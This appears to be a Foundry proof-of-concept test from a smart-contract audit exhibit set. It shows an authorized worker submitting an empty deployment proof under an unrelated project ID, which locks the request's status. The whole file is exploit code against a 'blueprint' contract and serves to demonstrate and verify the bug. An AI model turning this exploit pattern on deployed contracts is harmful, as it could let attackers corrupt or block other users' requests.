// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_23_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        address victim = address(0xBEEF);
        address other = address(0xCAFE);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 projectA = bytes32(uint256(0xA1));
        bytes32 projectB = _createProjectB(other);

        bytes32 reqA = _createPrivateRequest(victim, projectA, attacker);

        // Attacker is the authorized worker for reqA, but submits proof under unrelated projectB
        // with an empty proof string.
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectB, reqA, "");

        // Empty proof was accepted and stored.
        assertEq(bytes(blueprint.getDeploymentProof(reqA)).length, 0, "empty proof not stored");

        // Status was flipped to GeneratedProof: a second proof submission must revert.
        vm.prank(attacker);
        vm.expectRevert("Already submitted proof");
        blueprint.submitProofOfDeployment(projectB, reqA, "x");
    }

    function _createProjectB(address user) private returns (bytes32 projectB) {
        vm.prank(user);
        projectB = blueprint.createProjectID();
    }

    function _createPrivateRequest(address user, bytes32 projectId, address worker)
        private
        returns (bytes32 requestID)
    {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId,
            "proposal",
            worker,
            "server"
        );
    }
}
